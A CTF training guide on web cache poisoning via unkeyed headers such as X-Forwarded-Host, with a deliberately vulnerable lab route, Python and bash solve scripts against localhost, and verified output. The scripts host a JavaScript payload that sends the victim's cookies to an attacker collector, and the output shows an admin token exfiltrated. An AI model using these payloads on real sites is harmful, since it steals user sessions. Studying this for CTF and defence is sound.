# Web Cache Poisoning

> **Category:** Web · Advanced · **Difficulty:** Advanced · **Lab demo:** `solves/s33_cache.py` (verified ✔, real Chrome victim)
> **Related:** [06 HTTP analysis](../../challenge-types/http-request-and-response-analysis/README.md) · [32 Smuggling](../../challenge-types/http-request-smuggling/README.md) · [10 XSS](../../challenge-types/cross-site-scripting/README.md)
> **Practice first:** exercise W33 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** A cache stores responses keyed on *some* parts of the request (typically method + host + path + query). If the response also depends on an **unkeyed input** (a header such as `X-Forwarded-Host`), you can make the cache store a malicious response that is then served to every user requesting the same key.
- **Objective:** Serve your payload (script include, redirect, XSS) to other users, usually the admin bot.
- **Concepts:** Cache keys, unkeyed inputs, cache hit/miss and TTL, cache busters.
- **Why organisers use it:** It turns a "harmless" header reflection into a stored attack on everyone.
- **Difficulty:** Advanced.

## Recognition
- **Headers in responses:** `X-Cache: HIT/MISS`, `Age:`, `CF-Cache-Status`, `X-Cache-Hits`, `Cache-Control: public, max-age=…`, `Via: varnish`.
- **Behaviour:** The same request twice gives MISS then HIT; responses reflect a request header (often in absolute URLs: `<script src="//HOST/...">`, `<link rel=canonical>`, redirects).
- **Descriptions:** "Our CDN makes the site blazing fast", "Pages are cached for everyone", "The admin visits the homepage every minute".

## Prerequisites
- **Essential**
  - **Cache key:** the parts of a request the cache uses to decide "same request". Anything else is **unkeyed**.
  - **Unkeyed input that changes the response = poisoning primitive.** Common ones: `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, unkeyed query parameters (`utm_*`), cookies when not keyed.
  - **Poison only lands on a MISS:** when the cached clean copy is present you get HIT (and nothing is stored). You must send your request when the entry is absent or expired.
- **Helpful:** **Cache busters:** add a unique query parameter while testing so you don't poison the real page for others; switch to the real key for the final attack. `Vary:` declares extra keyed headers.
- **Advanced:** Fat GET (body in GET), parameter cloaking (`;` vs `&` parsing differences), cache deception (making the cache store a *private* page under a static-looking URL like `/account.css`).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp **Param Miner** extension | "Guess headers" finds unkeyed inputs automatically | essential for real targets |
| curl / requests | Manual HIT/MISS observation | watch `X-Cache` and `Age` |
| Your host | Serve the malicious JS at the path the app appends | mirror the path exactly |

### Scripts and automation
- **Poison-until-MISS loop** (from the solve):
  ```python
  for i in range(60):
      r = requests.get(URL, headers={"X-Forwarded-Host": EVIL})
      if r.headers.get("X-Cache") == "MISS": break
      time.sleep(1)
  ```
- **Header sweep with a buster:**
  ```bash
  for h in X-Forwarded-Host X-Host X-Forwarded-Server X-Original-URL X-Forwarded-Scheme; do
    echo "== $h"; curl -s "http://t/?cb=$RANDOM" -H "$h: zq1.example" | grep -o 'zq1.example[^"]*'; done
  ```

## Solving workflow
1. **Confirm caching:** request twice and watch `X-Cache`/`Age` go MISS → HIT.
2. **Use a cache buster** (`?cb=random`) for all tests from now on.
3. **Find unkeyed inputs:** Param Miner, or try `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Proto` and `X-Original-URL` and look for reflections.
4. **Confirm the poison:** request with the header (MISS, reflected), then request the same buster URL **without** the header. A HIT that still contains your value means unkeyed.
5. **Build the payload:** host what the reflected URL will load. Match the **full path** the page appends (e.g. `/static/analytics.js`).
6. **Poison the real key:** remove the buster and re-send the header until you get a **MISS** (cache expired), so your version is stored.
7. **Let the victim load the page** and collect the result.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our home page is cached for speed. The admin checks it regularly."* Target: `http://localhost:5000/cache/home?lang=en`.

**Vulnerable code** (cache key = path + query only; `X-Forwarded-Host` reflected into a script URL):
<!-- BEGIN lab-source routes/client.py:cache_home -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.get("/cache/home")
def cache_home():
    key = request.full_path                              # cache key ignores headers: the bug
    now = time.time()
    if key in CACHE and now - CACHE[key][0] < 10:
        r = make_response(CACHE[key][1])
        r.headers["X-Cache"] = "HIT"
        return r
    host = request.headers.get("X-Forwarded-Host", "localhost:5000")
    body = (f'<html><head><script src="http://{html.escape(host)}/static/analytics.js">'
            f"</script></head><body>Home</body></html>")
    CACHE[key] = (now, body)
    r = make_response(body)
    r.headers["X-Cache"] = "MISS"
    return r
```
<!-- END lab-source routes/client.py:cache_home -->

**Solve script:**
<!-- BEGIN demo-code s33 -->
_File: `challenges/web/scripts/lab/solves/s33_cache.py`_

```python
"""33 Web cache poisoning: X-Forwarded-Host is reflected into a <script src> but is not part
of the cache key. Poison the cached page so every visitor loads our script."""
import requests
from common import BASE, ATTACKER, step, show, host_page, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
requests.post(f"{BASE}/cache/clear")
URL = f"{BASE}/cache/home?lang=en"

step("Look for cache headers and reflected request headers")
r = requests.get(URL)
show("X-Cache", r.headers.get("X-Cache"))
show("body", r.text)
r = requests.get(URL)
show("X-Cache (again)", r.headers.get("X-Cache"))

step("Cache-buster param so tests don't poison real users, then probe X-Forwarded-Host")
r = requests.get(f"{BASE}/cache/home?cb=probe1", headers={"X-Forwarded-Host": "zq1.example"})
show("reflected", r.text)
r = requests.get(f"{BASE}/cache/home?cb=probe1")
show("plain request, same key", f"{r.headers.get('X-Cache')} {r.text[:90]}")
step("Header is unkeyed: a plain request gets the poisoned copy")

js = f"fetch('{ATTACKER}/collect?c='+encodeURIComponent(document.cookie))"
step("The app appends /static/analytics.js to our host, so host the script at that path")
show("hosted at", host_page("static/analytics.js", js))
step("Poison only lands on a MISS. Re-send until the cached copy expires (TTL ~10 s)")
import time
for attempt in range(30):
    r = requests.get(URL, headers={"X-Forwarded-Host": "localhost:5001/page"})
    print(f"    attempt {attempt + 1}: X-Cache={r.headers.get('X-Cache')}")
    if r.headers.get("X-Cache") == "MISS":
        break
    time.sleep(1)
show("poisoned entry", r.text[:110])

step("Victim (admin bot) visits the normal URL")
show("bot", admin_bot("33", URL))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
```
<!-- END demo-code s33 -->

**Actual output:**
<!-- BEGIN demo-output s33 -->
```text
$ python3 solves/s33_cache.py
[*] Look for cache headers and reflected request headers
    X-Cache: MISS
    body: <html><head><script src="http://localhost:5000/static/analytics.js"></script></head><body>Home</body></html>
    X-Cache (again): HIT
[*] Cache-buster param so tests don't poison real users, then probe X-Forwarded-Host
    reflected: <html><head><script src="http://zq1.example/static/analytics.js"></script></head><body>Home</body></html>
    plain request, same key: HIT <html><head><script src="http://zq1.example/static/analytics.js"></script></head><body>Hom
[*] Header is unkeyed: a plain request gets the poisoned copy
[*] The app appends /static/analytics.js to our host, so host the script at that path
    hosted at: http://localhost:5001/page/static/analytics.js
[*] Poison only lands on a MISS. Re-send until the cached copy expires (TTL ~10 s)
    attempt 1: X-Cache=HIT
    attempt 2: X-Cache=HIT
    attempt 3: X-Cache=HIT
    attempt 4: X-Cache=HIT
    attempt 5: X-Cache=HIT
    attempt 6: X-Cache=HIT
    attempt 7: X-Cache=HIT
    attempt 8: X-Cache=HIT
    attempt 9: X-Cache=HIT
    attempt 10: X-Cache=HIT
    attempt 11: X-Cache=MISS
    poisoned entry: <html><head><script src="http://localhost:5001/page/static/analytics.js"></script></head><body>Home</body></ht
[*] Victim (admin bot) visits the normal URL
    bot: {'bot': 'visited'}
    exfil: {'args': {'c': 'admin_token=FLAG{unkeyed_header_poisoned_cache}'}, 'body': '', 'path': '/collect?c=admin_token%3DFLAG%7Bunkeyed_header_poisoned_cache%7D'}
[+] FLAG: FLAG{unkeyed_header_poisoned_cache}
```
<!-- END demo-output s33 -->

**Interpretation:**
- MISS → HIT confirms caching. With buster `cb=probe1`, `X-Forwarded-Host: zq1.example` is reflected into the script `src`, and a **plain** request for the same buster URL returns the poisoned copy as a HIT: the header is unkeyed.
- The app builds `http://<XFH>/static/analytics.js`, so we host our script at `/page/static/analytics.js` and send `X-Forwarded-Host: localhost:5001/page`.
- The real URL was already cached clean, so our first 10 attempts were HITs (nothing stored). Attempt 11 arrived after the 10-second TTL expired: **MISS**, and our version was stored. The admin bot then loaded the poisoned page and our script sent its cookie to us.

**Lessons from building this lab:** both failures we hit while writing this demo are classic real-world ones. (1) We first poisoned while the entry was cached, so nothing happened: you must hit a MISS. (2) We first hosted the script at the wrong path: you must mirror the path the app appends.

**Why it works:** The cache believed two requests were identical (same key) when the application produced different responses for them. Fix: include every input that affects the response in the key (`Vary`), or stop reflecting unvalidated headers.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s33 -->
_File: `challenges/web/scripts/lab/solves/s33_cache.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 33 Web cache poisoning from a Kali terminal: watch X-Cache with curl -I, find the unkeyed reflected header,
# host the script at the path the page appends, re-send until a MISS stores our version.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001; U="$T/cache/home?lang=en"
curl -s -X POST $A/reset >/dev/null; curl -s -X POST $T/cache/clear >/dev/null
for i in 1 2; do curl -s -D - -o /dev/null "$U" | grep -i '^x-cache'; done
curl -s -H 'X-Forwarded-Host: zq1.example' "$T/cache/home?cb=probe1" | grep -o '<script[^>]*>' | head -1
curl -s -X POST --data-binary "fetch('$A/collect?c='+encodeURIComponent(document.cookie))" $A/page/static/analytics.js | jq -c .
for i in $(seq 1 30); do
  c=$(curl -s -D /tmp/wk/w33.h -o /tmp/wk/w33.b -H 'X-Forwarded-Host: localhost:5001/page' "$U"; grep -i '^x-cache' /tmp/wk/w33.h | tr -d '\r' | awk '{print $2}')
  [ "$c" = MISS ] && { echo "[*] attempt $i: MISS -> poisoned"; break; }; sleep 1
done
grep -o '<script[^>]*>' /tmp/wk/w33.b | head -1
curl -s -G $T/bot/visit --data-urlencode demo=33 --data-urlencode "url=$U" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w33
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w33 | head -1)"
```
<!-- END demo-kali s33 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s33 -->
```text
$ bash solves/s33_cache.sh
X-Cache: MISS
X-Cache: HIT
<script src="http://zq1.example/static/analytics.js">
{"stored":"static/analytics.js","url":"http://localhost:5001/page/static/analytics.js"}
[*] attempt 11: MISS -> poisoned
<script src="http://localhost:5001/page/static/analytics.js">
{"bot":"visited"}
{"c":"admin_token=FLAG{unkeyed_header_poisoned_cache}"}
[+] FLAG: FLAG{unkeyed_header_poisoned_cache}
```
<!-- END demo-kali-output s33 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Testing without a buster:** you may poison the live page for other players. Be careful on shared infrastructure.
- **Poisoning while HIT:** nothing is stored. Wait for expiry (read `max-age`/`Age`).
- **Wrong payload path:** the reflected host gets a path appended. Host exactly that path.
- **Header stripped by the real CDN** but not in local tests: try alternatives (`X-Host`, `Forwarded`).
- **Dead end:** no unkeyed input changes the response (Param Miner finds nothing), or the response is `Cache-Control: private/no-store`.

### Advanced techniques and variations
- **Unkeyed query parameters:** `?utm_content=<script>` reflected but excluded from the key.
- **Parameter cloaking:** `/?lang=en&utm_content=x;lang=<payload>`, where cache and app split parameters differently.
- **Cache deception:** `/my-account/nonexistent.css` cached as "static" but contains the victim's private page; then you read it.
- **Combine with smuggling** ([32](../../challenge-types/http-request-smuggling/README.md)) to poison arbitrary keys.

## Quick reference
| | |
|---|---|
| **Recognise** | `X-Cache`/`Age`/`CF-Cache-Status`; header reflected in page |
| **First 3 actions** | MISS→HIT check · buster + `X-Forwarded-Host` reflection · plain request on same key returns poison? |
| **Tools** | Burp Param Miner, curl, hosted JS |
| **Key steps** | host payload at the appended path · re-send until MISS on real key · let victim visit |
| **Next steps** | XSS via poisoned script → exfil |
| **Pitfalls** | no buster, poisoning on HIT, wrong path |
